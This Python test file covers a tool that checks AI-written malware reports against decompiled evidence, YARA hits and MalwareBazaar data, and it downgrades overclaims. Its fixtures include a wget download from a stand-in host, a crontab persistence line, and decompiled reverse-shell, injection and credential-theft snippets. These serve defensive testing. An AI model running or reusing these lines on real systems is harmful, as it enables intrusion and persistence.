# SPDX-License-Identifier: GPL-2.0-or-later
# Copyright (C) 2026 The LanPulse authors
"""Evidence-checked AI malware reports: cited claims, confidence labels, the rule checks and the model verifier.

The evidence below is modelled on a real Mirai-style MIPS ELF the local model over-read: it called a cleanup of the
bot's own hidden copies "competitor killing", claimed C2 on port 80 from one function with no port in it, and called
an accept loop (the single-instance lock) a C2 channel."""
import json
import pathlib
import sys
import unittest
import urllib.error
from types import SimpleNamespace as NS
from unittest import mock

ROOT = pathlib.Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

import analyst
import claimcheck

SHA = "e" * 64

REPORT = {
    "program": {"format": "Executable and Linking Format (ELF)", "language": "MIPS:BE:32:default"},
    "function_count": 212,
    "imports": [],
    "functions": [
        {"name": "FUN_00400a10", "address": "00400a10", "size": 300, "score": 9, "why": ["calls bind", "calls listen", "calls accept"]},
        {"name": "FUN_00401200", "address": "00401200", "size": 220, "score": 12, "why": ["calls connect"]},
        {"name": "FUN_00401800", "address": "00401800", "size": 120, "score": 6, "why": ["runs a shell command"]},
        {"name": "FUN_00402000", "address": "00402000", "size": 180, "score": 5, "why": ["writes a file"]},
        {"name": "FUN_00402400", "address": "00402400", "size": 140, "score": 4, "why": ["calls connect"]},
    ],
    "strings": [
        {"address": "00410000", "value": "rm -rf .rrfxd .d", "used_by": ["FUN_00401800"]},
        {"address": "00410020", "value": "/tmp/.rrfxd", "used_by": ["FUN_00402000"]},
        {"address": "00410040", "value": "cnc.badhost.example:23", "used_by": ["FUN_00402400"]},
    ],
    "decompiled": [
        {"name": "FUN_00400a10", "address": "00400a10", "c":
         "void FUN_00400a10(void) {\n  fd = sys_socket(2,1,0);\n  local_20.sin_port = 0xbc9a;\n"
         "  sys_bind(fd,&local_20,0x10);\n  sys_listen(fd,1);\n  while (true) { c = sys_accept(fd,0,0); sys_close(c); }\n}"},
        {"name": "FUN_00401200", "address": "00401200", "c":
         "void FUN_00401200(uint param_1) {\n  fd = sys_socket(2,1,0);\n  local_18.sin_addr = param_1;\n"
         "  sys_connect(fd,&local_18,0x10);\n  FUN_00402800(fd);\n}"},
        {"name": "FUN_00401800", "address": "00401800", "c": "void FUN_00401800(void) {\n  system(\"rm -rf .rrfxd .d\");\n}"},
        {"name": "FUN_00402400", "address": "00402400", "c":
         "void FUN_00402400(void) {\n  fd = sys_socket(2,1,0);\n  local_18.sin_port = htons(0x17);\n"
         "  sys_connect(fd,&local_18,0x10);\n}"},
    ],
}
SAMPLE = {
    "sha256": SHA, "kind": "elf", "names": ["mips"], "families": ["Mirai"],
    "yara": {"matches": [{"rule": "Linux_Trojan_Mirai_b14f4c5d", "tags": ["mirai"], "description": "Mirai botnet"}]},
    "malwarebazaar": {"status": "found", "signature": "Mirai", "tags": ["elf", "mips", "mirai"]},
}

OVERREACH = {
    "claims": [
        {"text": "It kills competing bots by running rm -rf .rrfxd .d.", "kind": "competitor_killing",
         "confidence": "confirmed", "evidence": ["0x00401800", "0x00410000"]},
        {"text": "It talks to its C2 server on port 80.", "kind": "c2", "confidence": "confirmed", "evidence": ["FUN_00401200"]},
        {"text": "An accept loop is its C2 channel.", "kind": "c2", "confidence": "likely", "evidence": ["00400a10"]},
        {"text": "It is a Mirai variant.", "kind": "family", "confidence": "confirmed", "family": "Mirai", "evidence": []},
        {"text": "It exploits CVE-2017-17215.", "kind": "propagation", "confidence": "confirmed", "evidence": ["0x00499999"]},
        {"text": "It connects out to cnc.badhost.example on port 23.", "kind": "c2", "confidence": "confirmed",
         "evidence": ["0x00402400", "0x00410040"]},
    ],
    "not_enough_evidence": ["Where FUN_00401200 gets its address from."],
    "defensive_actions": ["Block cnc.badhost.example."],
}


def pack(sample=SAMPLE):
    return claimcheck.build_pack(sample, REPORT, None, [])


def checked(report=OVERREACH, sample=SAMPLE):
    return claimcheck.check_claims(claimcheck.parse_claims(json.loads(json.dumps(report))), pack(sample), ["mips"])


class Pack(unittest.TestCase):
    def test_functions_strings_and_grounding_have_citable_ids(self):
        items = pack()["items"]
        f = items["0x00400a10"]
        self.assertEqual(f["type"], "function")
        self.assertTrue({"bind", "listen", "accept", "socket"} <= set(f["net"]))
        self.assertNotIn("connect", f["net"])
        self.assertIn(23, items["0x00402400"]["ports"])                  # htons(0x17)
        self.assertIn("cnc.badhost.example", items["0x00402400"]["hosts"])
        self.assertEqual(items["0x00401200"]["ports"], [])
        self.assertEqual(items["0x00410000"]["value"], "rm -rf .rrfxd .d")
        self.assertIn("yara:Linux_Trojan_Mirai_b14f4c5d", items)
        self.assertEqual(items["malwarebazaar"]["signature"], "Mirai")
        self.assertEqual(items["hint:0"]["type"], "family_hint")

    def test_the_prompt_view_stays_within_budget(self):
        big = dict(REPORT, decompiled=[{"name": f"FUN_{i:08x}", "address": f"{i:08x}", "c": "x" * 8000} for i in range(0x500000, 0x500040)])
        view = claimcheck.prompt_view(claimcheck.build_pack(SAMPLE, big), max_chars=20000)
        self.assertLessEqual(len(view), 21000)
        data = json.loads(view)
        self.assertEqual(data["functions"][0]["id"][:4], "0x00")
        self.assertIn("other_evidence", data)


class Rules(unittest.TestCase):
    def setUp(self):
        out = checked()
        self.kept = {c["text"]: c for c in out["claims"]}
        self.dropped = {c["text"]: c for c in out["dropped"]}

    def test_deleting_its_own_copies_is_not_competitor_killing(self):
        c = self.kept["It kills competing bots by running rm -rf .rrfxd .d."]
        self.assertEqual(c["confidence"], "speculative")
        note = " ".join(c["notes"])
        self.assertIn("process listing and kill()", note)
        self.assertIn("own copies", note)                               # .rrfxd is also a path it writes

    def test_a_port_needs_to_be_shown_as_a_port(self):
        c = self.kept["It talks to its C2 server on port 80."]
        self.assertEqual(c["confidence"], "speculative")
        self.assertTrue(any("Port 80" in n for n in c["notes"]))

    def test_an_accept_loop_is_a_listener_not_c2(self):
        c = self.kept["An accept loop is its C2 channel."]
        self.assertEqual(c["confidence"], "speculative")
        self.assertTrue(any("listener" in n for n in c["notes"]))

    def test_family_is_grounded_in_yara_and_malwarebazaar(self):
        c = self.kept["It is a Mirai variant."]
        self.assertEqual(c["confidence"], "confirmed")
        self.assertIn("yara:Linux_Trojan_Mirai_b14f4c5d", c["evidence"])
        self.assertIn("malwarebazaar", c["evidence"])

    def test_family_without_yara_or_malwarebazaar_is_a_self_label(self):
        bare = {k: v for k, v in SAMPLE.items() if k not in ("yara", "malwarebazaar")}
        out = checked(sample=bare)
        c = next(c for c in out["claims"] if c["kind"] == "family")
        self.assertEqual(c["confidence"], "speculative")
        self.assertTrue(any("self-label" in n for n in c["notes"]))
        one = dict(bare, yara=SAMPLE["yara"])
        c = next(c for c in checked(sample=one)["claims"] if c["kind"] == "family")
        self.assertEqual(c["confidence"], "likely")

    def test_claims_citing_nothing_real_are_dropped(self):
        c = self.dropped["It exploits CVE-2017-17215."]
        self.assertIn("cites no evidence", " ".join(c["notes"]))
        self.assertIn("0x00499999", c["notes"][0])

    def test_a_well_supported_c2_claim_keeps_its_confidence(self):
        c = self.kept["It connects out to cnc.badhost.example on port 23."]
        self.assertEqual((c["confidence"], c["notes"]), ("confirmed", []))   # connect, host and port all cited
        good = {"claims": [{"text": "It can connect to cnc.badhost.example on port 23 (command and control).",
                            "kind": "c2", "confidence": "confirmed", "evidence": ["0x00402400", "0x00410040"]}]}
        c = checked(good)["claims"][0]
        self.assertEqual((c["confidence"], c["notes"]), ("confirmed", []))

    def test_confidence_is_never_raised(self):
        low = {"claims": [{"text": "It can connect to cnc.badhost.example on port 23.", "kind": "c2",
                           "confidence": "speculative", "evidence": ["0x00402400"]}]}
        self.assertEqual(checked(low)["claims"][0]["confidence"], "speculative")

    def test_bad_model_output_is_cleaned_or_refused(self):
        self.assertIsNone(claimcheck.parse_claims("not json"))
        self.assertIsNone(claimcheck.parse_claims({"final": "prose"}))
        p = claimcheck.parse_claims({"claims": [{"text": "x", "kind": "weird", "confidence": "certain", "evidence": "0x1234"}, "junk"]})
        self.assertEqual(p["claims"][0]["kind"], "other")
        self.assertEqual(p["claims"][0]["confidence"], "speculative")
        self.assertEqual(p["claims"][0]["evidence"], ["0x1234"])


class OtherPlatforms(unittest.TestCase):
    """The same rules for Windows (WinINet, Toolhelp, TerminateProcess) and Go (net.Dial) programs."""
    PE = {
        "program": {"format": "Portable Executable (PE)", "language": "x86:LE:64:default"},
        "imports": ["WININET.DLL::InternetOpenUrlA", "KERNEL32.DLL::TerminateProcess"],
        "functions": [{"name": "FUN_140001000", "address": "140001000", "size": 200, "score": 10, "why": []},
                      {"name": "FUN_140002000", "address": "140002000", "size": 200, "score": 8, "why": []},
                      {"name": "FUN_140003000", "address": "140003000", "size": 200, "score": 6, "why": []}],
        "strings": [{"address": "140010000", "value": "http://panel.badhost.example:8080/gate.php", "used_by": ["FUN_140001000"]},
                    {"address": "140010100", "value": "xmrig.exe", "used_by": ["FUN_140002000"]}],
        "decompiled": [
            {"name": "FUN_140001000", "address": "140001000", "c":
             "void FUN_140001000(void) {\n  h = InternetOpenA(0,0,0,0,0);\n"
             "  InternetOpenUrlA(h,\"http://panel.badhost.example:8080/gate.php\",0,0,0,0);\n}"},
            {"name": "FUN_140002000", "address": "140002000", "c":
             "void FUN_140002000(void) {\n  s = CreateToolhelp32Snapshot(2,0);\n  while (Process32NextW(s,&e)) {\n"
             "    if (wcsicmp(e.szExeFile,L\"xmrig.exe\") == 0) TerminateProcess(OpenProcess(1,0,e.th32ProcessID),0);\n  }\n}"},
            {"name": "FUN_140003000", "address": "140003000", "c":
             "void FUN_140003000(void) {\n  WSAStartup(0x202,&d);\n  s = socket(2,1,6);\n  bind(s,&a,0x10);\n"
             "  listen(s,5);\n  while (1) accept(s,0,0);\n}"}]}

    def run_claims(self, report, claims):
        p = claimcheck.build_pack({"sha256": SHA}, report, None, [])
        return {c["text"]: c for c in claimcheck.check_claims(claimcheck.parse_claims({"claims": claims}), p)["claims"]}, p

    def test_windows_network_and_process_killing_are_recognised(self):
        kept, p = self.run_claims(self.PE, [
            {"text": "It can send requests to its C2 panel.badhost.example on port 8080.", "kind": "c2",
             "confidence": "confirmed", "evidence": ["0x140001000", "0x140010000"]},
            {"text": "It kills competing miners such as xmrig.exe.", "kind": "competitor_killing",
             "confidence": "confirmed", "evidence": ["0x140002000"]},
            {"text": "Its accept loop is the C2 channel.", "kind": "c2", "confidence": "likely", "evidence": ["0x140003000"]}])
        self.assertIn("connect", p["items"]["0x140001000"]["net"])
        self.assertTrue({"readdir", "kill"} <= set(p["items"]["0x140002000"]["net"]))
        c2 = kept["It can send requests to its C2 panel.badhost.example on port 8080."]
        self.assertEqual((c2["confidence"], c2["notes"]), ("confirmed", []))
        killer = kept["It kills competing miners such as xmrig.exe."]
        self.assertEqual((killer["confidence"], killer["notes"]), ("confirmed", []))
        self.assertEqual(kept["Its accept loop is the C2 channel."]["confidence"], "speculative")

    def test_go_net_dial_counts_as_an_outbound_connection(self):
        go = {"functions": [{"name": "main.beacon", "address": "004a1000", "size": 400, "score": 9, "why": [],
                             "calls": ["net.(*Dialer).DialContext"]}],
              "strings": [{"address": "004c0000", "value": "relay.badhost.example:443", "used_by": ["main.beacon"]}]}
        kept, p = self.run_claims(go, [{"text": "main.beacon can connect to its C2 at relay.badhost.example:443.",
                                        "kind": "c2", "confidence": "likely", "evidence": ["main.beacon", "0x004c0000"]}])
        self.assertIn("connect", p["items"]["0x004a1000"]["net"])
        c = next(iter(kept.values()))
        self.assertEqual((c["confidence"], c["notes"]), ("likely", []))


class MalwareTypes(unittest.TestCase):
    """Each kind of behaviour stands when its cited evidence shows it and is lowered when it does not, across Windows,
    Linux, Go and script samples."""
    FUNCS = {
        # address: (decompiled C, strings it uses)
        "00500000": ("void f(void) { x = 1; y = x + 2; }", []),                                   # shows nothing
        "00501000": ("void f(void) { CryptAcquireContextW(&p,0,0,0x18,0); CryptEncrypt(k,0,1,0,b,&n,m); MoveFileExW(a,b,1); }",
                     ["README_DECRYPT.txt"]),
        "00502000": ("void f(void) { RegSetValueExW(h,L\"upd\",0,1,p,n); }", ["Software\\Microsoft\\Windows\\CurrentVersion\\Run"]),
        "00503000": ("void f(void) { p = VirtualAllocEx(h,0,n,0x3000,0x40); WriteProcessMemory(h,p,b,n,0); CreateRemoteThread(h,0,0,p,0,0,0); }", []),
        "00504000": ("void f(void) { SetWindowsHookExW(13,cb,0,0); }", []),
        "00505000": ("void f(void) { CryptUnprotectData(&in,0,0,0,0,0,&out); }", ["\\Google\\Chrome\\User Data\\Default\\Login Data"]),
        "00506000": ("void f(void) { system(cmd); }", ["stratum+tcp://pool.minexmr.example:4444", "--donate-level=1"]),
        "00507000": ("void f(void) { fd = sys_socket(2,3,0x11); while (1) sys_sendto(fd,buf,n,0,&a,0x10); }", ["udpplain"]),
        "00508000": ("void f(void) { fd = sys_socket(2,1,0); sys_connect(fd,&a,0x10); }", ["root", "admin", "/bin/busybox"]),
        "00509000": ("void f(void) { URLDownloadToFileW(0,L\"http://dl.badhost.example/p.exe\",path,0,0); }", ["http://dl.badhost.example/p.exe"]),
        "0050a000": ("void f(void) { sys_dup2(s,0); sys_execve(\"/bin/sh\",argv,0); }", ["/bin/sh"]),
        "0050b000": ("void f(void) { if (IsDebuggerPresent()) ExitProcess(0); }", []),
        "0050c000": ("void f(void) { fd = sys_open(\"/proc/self/status\",0); }", ["TracerPid"]),
    }
    CLAIMS = [
        ("It encrypts the victim's files for ransom.", "capability", "00501000"),
        ("It persists by adding itself to the Run key.", "persistence", "00502000"),
        ("It injects code into another process.", "capability", "00503000"),
        ("It logs keystrokes.", "capability", "00504000"),
        ("It steals saved browser passwords.", "capability", "00505000"),
        ("It mines Monero.", "capability", "00506000"),
        ("It launches UDP floods (DDoS).", "capability", "00507000"),
        ("It spreads by brute-forcing telnet logins.", "propagation", "00508000"),
        ("It downloads a second-stage payload.", "capability", "00509000"),
        ("It opens a reverse shell.", "capability", "0050a000"),
        ("It has anti-debugging checks.", "evasion", "0050b000"),
        ("It detects a debugger through TracerPid.", "evasion", "0050c000"),
    ]

    def pack(self):
        report = {"functions": [], "strings": [], "decompiled": []}
        for n, (addr, (c, strs)) in enumerate(self.FUNCS.items()):
            name = f"FUN_{addr}"
            report["functions"].append({"name": name, "address": addr, "size": 0x100, "score": 5, "why": []})
            report["decompiled"].append({"name": name, "address": addr, "c": c})
            for k, v in enumerate(strs):
                report["strings"].append({"address": f"{int(addr, 16) + 0x80000 + k * 0x10:08x}", "value": v, "used_by": [name]})
        return claimcheck.build_pack({"sha256": SHA}, report, None, [])

    def run_claims(self, use_real_evidence: bool):
        claims = [{"text": t, "kind": k, "confidence": "confirmed", "evidence": ["0x" + (a if use_real_evidence else "00500000")]}
                  for t, k, a in self.CLAIMS]
        return claimcheck.check_claims(claimcheck.parse_claims({"claims": claims}), self.pack())["claims"]

    def test_behaviour_shown_by_its_evidence_stands(self):
        for c in self.run_claims(True):
            with self.subTest(c["text"]):
                self.assertEqual((c["confidence"], c["notes"]), ("confirmed", []))

    def test_behaviour_its_evidence_does_not_show_is_lowered(self):
        for c in self.run_claims(False):
            with self.subTest(c["text"]):
                self.assertEqual(c["confidence"], "speculative")
                self.assertTrue(any("needs" in n for n in c["notes"]), c["notes"])

    def test_script_lines_count_as_evidence(self):
        sample = {"sha256": SHA, "kind": "script", "script_analysis": {"behaviors": [
            {"id": "persistence-cron", "evidence": [{"line": 7, "text": "(crontab -l; echo '* * * * * /tmp/.x') | crontab -"}]},
            {"id": "download", "evidence": [{"line": 3, "text": "wget http://dl.badhost.example/x86 -O /tmp/.x"}]}]}}
        p = claimcheck.build_pack(sample)
        claims = [{"text": "It persists through a cron job.", "kind": "persistence", "confidence": "confirmed", "evidence": ["line:7"]},
                  {"text": "It downloads a binary for x86.", "kind": "capability", "confidence": "confirmed", "evidence": ["line:3"]},
                  {"text": "It persists through a cron job.", "kind": "persistence", "confidence": "confirmed", "evidence": ["line:3"]}]
        out = claimcheck.check_claims(claimcheck.parse_claims({"claims": claims}), p)["claims"]
        self.assertEqual([c["confidence"] for c in out], ["confirmed", "confirmed", "speculative"])

    def test_the_prompt_holds_every_behaviour_to_the_same_rule(self):
        for word in ("persistence", "injection", "credential theft", "mining", "anti-analysis", "Windows, Linux and Go"):
            self.assertIn(word, claimcheck.CLAIMS_INSTRUCTIONS)


class InvestigationReportRules(unittest.TestCase):
    """Rules that wrongly lowered true claims in a real local-model report on a Mirai fork."""

    LISTEN = ("void f(void) { fd = socket(2,1,0); a.sin_addr = 0x100007f; a.sin_port = 0x61f9; "
              "if (bind(fd,&a,0x10) == -1) { kill_other(); } listen(fd,1); }")
    DNS = "void g(void) { fd = socket(2,2,0); a.sin_port = 0x3500; sendto(fd,q,n,0,&a,0x10); }"

    def pack(self, language="MIPS:LE:32:default", exploits=()):
        report = {"program": {"language": language},
                  "functions": [{"name": "FUN_00400100", "address": "00400100", "size": 0x100, "score": 5, "why": []},
                                {"name": "FUN_00400200", "address": "00400200", "size": 0x100, "score": 5, "why": []}],
                  "decompiled": [{"name": "FUN_00400100", "address": "00400100", "c": self.LISTEN},
                                 {"name": "FUN_00400200", "address": "00400200", "c": self.DNS}],
                  "strings": []}
        return claimcheck.build_pack({"sha256": SHA, "exploits": list(exploits)}, report, None, [])

    def check(self, text, kind, evidence, pack=None):
        claims = [{"text": text, "kind": kind, "confidence": "likely", "evidence": evidence}]
        return claimcheck.check_claims(claimcheck.parse_claims({"claims": claims}), pack or self.pack())["claims"][0]

    def test_port_stores_are_read_in_the_programs_byte_order(self):
        self.assertEqual(claimcheck.code_ports("a.sin_port = 0x61f9;", False), {63841})
        self.assertEqual(claimcheck.code_ports("a.sin_port = 0x61f9;", True), {25081})
        self.assertEqual(claimcheck.code_ports("a.sin_port = 0x61f9;"), {25081, 63841})
        self.assertEqual(claimcheck.code_ports("a.sin_port = htons(23);", False), {23})
        self.assertIs(self.pack()["big_endian"], False)
        self.assertIs(self.pack("MIPS:BE:32:default")["big_endian"], True)

    def test_dns_port_from_a_sockaddr_store_stands(self):
        c = self.check("FUN_00400200 sends DNS queries to port 53.", "capability", ["0x00400200"])
        self.assertEqual(c["confidence"], "likely", c["notes"])

    def test_a_lock_listener_said_not_to_be_c2_is_not_checked_as_c2(self):
        c = self.check("FUN_00400100 binds a lock listener on 127.0.0.1 port 63841, not an outbound C2 or a backdoor.",
                       "capability", ["0x00400100"])
        self.assertEqual(c["confidence"], "likely", c["notes"])

    def test_c2_on_a_listen_port_is_lowered(self):
        c = self.check("It talks to its C2 on port 63841.", "c2", ["0x00400100"])
        self.assertEqual(c["confidence"], "speculative")
        c = self.check("It talks to its C2 on port 25081.", "c2", ["0x00400100"])
        self.assertEqual(c["confidence"], "speculative")

    def test_cve_matches_a_recognised_exploit(self):
        ex = [{"name": "Huawei HG532 command injection", "cve": "CVE-2017-17215", "match": "/ctrlt/DeviceUpgrade_1"}]
        p = self.pack(exploits=ex)
        ids = [i for i in p["items"] if i.startswith("exploit:")]
        self.assertTrue(ids)
        c = self.check("It exploits Huawei HG532 routers (CVE-2017-17215).", "propagation", ids, p)
        self.assertNotEqual(c["confidence"], "speculative", c["notes"])
        c = self.check("It exploits CVE-2021-44228.", "propagation", ids, p)
        self.assertEqual(c["confidence"], "speculative")

    def test_soap_command_injection_is_not_process_injection(self):
        ex = [{"name": "Huawei HG532 command injection", "cve": "CVE-2017-17215", "match": "/ctrlt/DeviceUpgrade_1"}]
        p = self.pack(exploits=ex)
        ids = [i for i in p["items"] if i.startswith("exploit:")]
        c = self.check("It sends a SOAP command injection to /ctrlt/DeviceUpgrade_1.", "propagation", ids, p)
        self.assertFalse(any("inject" in n.lower() and "process" in n.lower() for n in c["notes"]), c["notes"])

    def test_spreading_over_a_service_needs_that_service(self):
        c = self.check("It spreads by brute-forcing SSH logins.", "propagation", ["0x00400200"])
        self.assertEqual(c["confidence"], "speculative")


class Verifier(unittest.TestCase):
    def test_verdicts_drop_and_downgrade(self):
        out = checked()
        n = {c["text"]: i for i, c in enumerate(out["claims"], 1)}
        v = [{"n": n["It is a Mirai variant."], "verdict": "partial", "reason": "only YARA and a tag"},
             {"n": n["It connects out to cnc.badhost.example on port 23."], "verdict": "unsupported", "reason": "no"},
             {"n": "junk", "verdict": "unsupported"}]
        after = claimcheck.apply_verdicts(out, v)
        fam = next(c for c in after["claims"] if c["kind"] == "family")
        self.assertEqual(fam["confidence"], "likely")
        self.assertIn("It connects out to cnc.badhost.example on port 23.", [c["text"] for c in after["dropped"]])

    def test_verifier_sees_only_the_cited_evidence(self):
        out = checked()
        batches = claimcheck.verifier_batches(out, pack(), max_chars=600)
        self.assertGreater(len(batches), 1)
        text = "".join(t for _, t in batches)
        self.assertIn("CLAIM 1", text)
        self.assertIn("sys_accept", text)
        first = batches[0][1]
        self.assertNotIn("sys_accept", first.split("CLAIM 2")[0])

    def test_report_leads_with_counts_and_marks_dropped_claims(self):
        text = claimcheck.render(checked(), pack(), verified_by_model=False)
        first = text.splitlines()[0]
        self.assertTrue(first.startswith("Most supported finding: It is a Mirai variant."))
        self.assertIn("1 dropped", first)
        self.assertIn("## Not enough evidence", text)
        self.assertIn("- It exploits CVE-2017-17215. (Dropped: it cites no evidence", text)
        self.assertIn("model-based evidence check did not run", text)
        nothing = claimcheck.render({"claims": [], "not_enough_evidence": ["All of it."]}, pack())
        self.assertTrue(nothing.startswith("Not enough evidence"))


class SampleAnalysis(unittest.TestCase):
    """investigate_sample end to end with a fake model: claims in, checked report out."""

    def nm(self):
        evidence = {"sample": dict(SAMPLE, ghidra={"status": "done"}, strings=["x"]), "session_records": [],
                    "session_count": 0, "runtime_events": [], "related_campaigns": [], "archive_members": [], "came_from": []}
        return NS(settings={"ai": {"enabled": True, "provider": "ollama", "model": "qwen3.5:35b"}},
                  honeyan=NS(sample_evidence=lambda sha, scan_yara=True: evidence),
                  ghidra=NS(result=lambda sha: {"status": "done", "report": REPORT}, index=lambda sha: None))

    def test_claims_are_checked_and_verified(self):
        calls = []
        replies = iter(["<think>reasoning</think>" + json.dumps(OVERREACH),
                        json.dumps({"results": [{"n": 1, "verdict": "supported"}]})])

        def chat(cfg, system, messages, timeout=120, max_tokens=1024, **kw):
            calls.append((system, messages, kw))
            return analyst._strip_thinking(next(replies))
        with mock.patch.object(analyst, "call_chat", chat), mock.patch.object(analyst, "list_models", lambda c: []):
            r = analyst.investigate_sample(self.nm(), SHA)
        self.assertNotIn("error", r)
        self.assertEqual(len(calls), 2)
        system, messages, kw = calls[0]
        self.assertIn("not_enough_evidence", system)
        self.assertEqual(kw["temperature"], 0.0)
        self.assertEqual(kw["json_schema"], claimcheck.CLAIMS_SCHEMA)
        self.assertIn('"id": "0x00400a10"', messages[0]["content"])
        self.assertIn("yara:Linux_Trojan_Mirai_b14f4c5d", messages[0]["content"])
        self.assertEqual(calls[1][0], claimcheck.VERIFIER_SYSTEM_PROMPT)
        self.assertIn("**Speculative** (competitor killing)", r["answer"])
        self.assertIn("- It exploits CVE-2017-17215. (Dropped: it cites no evidence", r["answer"])
        self.assertEqual(r["checked"]["model_check"], "done")

    def test_prose_is_shown_but_marked_unchecked(self):
        with mock.patch.object(analyst, "call_chat", lambda *a, **k: "It is Mirai."), \
             mock.patch.object(analyst, "list_models", lambda c: []):
            r = analyst.investigate_sample(self.nm(), SHA)
        self.assertTrue(r["answer"].startswith("**Unchecked:**"))
        self.assertIsNone(r["checked"])

    def test_a_failed_verifier_keeps_the_rule_checked_report(self):
        replies = iter([json.dumps(OVERREACH)])

        def chat(cfg, system, messages, timeout=120, max_tokens=1024, **kw):
            if system == claimcheck.VERIFIER_SYSTEM_PROMPT:
                raise urllib.error.URLError("down")
            return next(replies)
        with mock.patch.object(analyst, "call_chat", chat), mock.patch.object(analyst, "list_models", lambda c: []):
            r = analyst.investigate_sample(self.nm(), SHA)
        self.assertEqual(r["checked"]["model_check"], "failed")
        self.assertIn("did not run", r["answer"])


class Provider(unittest.TestCase):
    CFG = {"provider": "ollama", "base_url": "http://127.0.0.1:11434", "model": "qwen3.5:35b"}

    def test_ollama_gets_low_temperature_and_a_schema_and_thinking_is_removed(self):
        sent = []

        def post(url, payload, headers, timeout):
            sent.append(payload)
            return {"message": {"content": "<think>hmm {\"claims\": 1}</think>\n{\"claims\": []}"}, "prompt_eval_count": 10}
        with mock.patch.object(analyst, "_http_json", post):
            out = analyst.call_chat(self.CFG, "sys", [{"role": "user", "content": "q"}], temperature=0.0,
                                    json_schema=claimcheck.CLAIMS_SCHEMA)
        self.assertEqual(out, '{"claims": []}')
        self.assertEqual(sent[0]["options"]["temperature"], 0.0)
        self.assertEqual(sent[0]["format"], claimcheck.CLAIMS_SCHEMA)

    def test_an_older_ollama_that_refuses_the_schema_is_asked_again_without_it(self):
        sent = []

        def post(url, payload, headers, timeout):
            sent.append(dict(payload))
            if "format" in payload:
                raise urllib.error.HTTPError(url, 400, "bad format", {}, None)
            return {"message": {"content": "ok"}}
        with mock.patch.object(analyst, "_http_json", post):
            self.assertEqual(analyst.call_chat(self.CFG, "sys", [], json_schema={"type": "object"}), "ok")
        self.assertEqual(["format" in p for p in sent], [True, False])


if __name__ == "__main__":
    unittest.main()


class DefensiveActions(unittest.TestCase):
    PACK = claimcheck.build_pack({}, {
        "functions": [{"name": "FUN_00424d80", "address": "00424d80", "score": 5}],
        "decompiled": [{"name": "FUN_00424d80", "address": "00424d80", "c": "a.sin_port = htons(2353);\nconnect(fd, &a, 16);"}],
        "strings": [{"address": "00427d58", "value": "/dev/watchdog", "used_by": []}]})

    def test_ports_paths_and_hosts_are_looked_up(self):
        out = claimcheck.check_actions(["Block outbound connections on ports 80, 443, and custom ports like 9982",
                                        "Watch for new processes binding to port 2353",
                                        "Check access to /dev/watchdog* and /proc/net/tcp",
                                        "Block cnc.example.st", "Scan endpoints with YARA"], self.PACK)
        notes = [" ".join(a["notes"]) for a in out]
        self.assertIn("Ports 80, 443, 9982 do not appear", notes[0])
        self.assertIn("also blocks normal web traffic", notes[0])
        self.assertIn("Port 2353 is in the evidence: 0x00424d80 FUN_00424d80.", notes[1])
        self.assertIn("/dev/watchdog* is in the evidence.", notes[2])
        self.assertIn("/proc/net/tcp does not appear", notes[2])
        self.assertIn("cnc.example.st does not appear", notes[3])
        self.assertEqual(out[4]["notes"], [])

    def test_extra_ports_from_the_static_report_count(self):
        out = claimcheck.check_actions(["Watch port 23"], self.PACK, extra_ports=[23])
        self.assertIn("Port 23 is in the evidence: the static report.", out[0]["notes"])

    def test_rendered_report_shows_the_checks(self):
        md = claimcheck.render({"claims": [], "dropped": [], "defensive_actions": ["Block port 9982"]}, self.PACK)
        self.assertIn("- Block port 9982\n  - Check: Port 9982 does not appear", md)

    def test_watchdog_persistence_gets_explained(self):
        rep = {"claims": [{"text": "Opens /dev/watchdog for persistence", "kind": "persistence", "confidence": "likely",
                           "evidence": ["0x00427d58"], "family": ""}]}
        c = claimcheck.check_claims(claimcheck.parse_claims({**rep, "not_enough_evidence": [], "defensive_actions": []}), self.PACK)
        notes = " ".join(c["claims"][0]["notes"])
        self.assertIn("stop the hardware watchdog from rebooting", notes)
        self.assertEqual(c["claims"][0]["confidence"], "speculative")
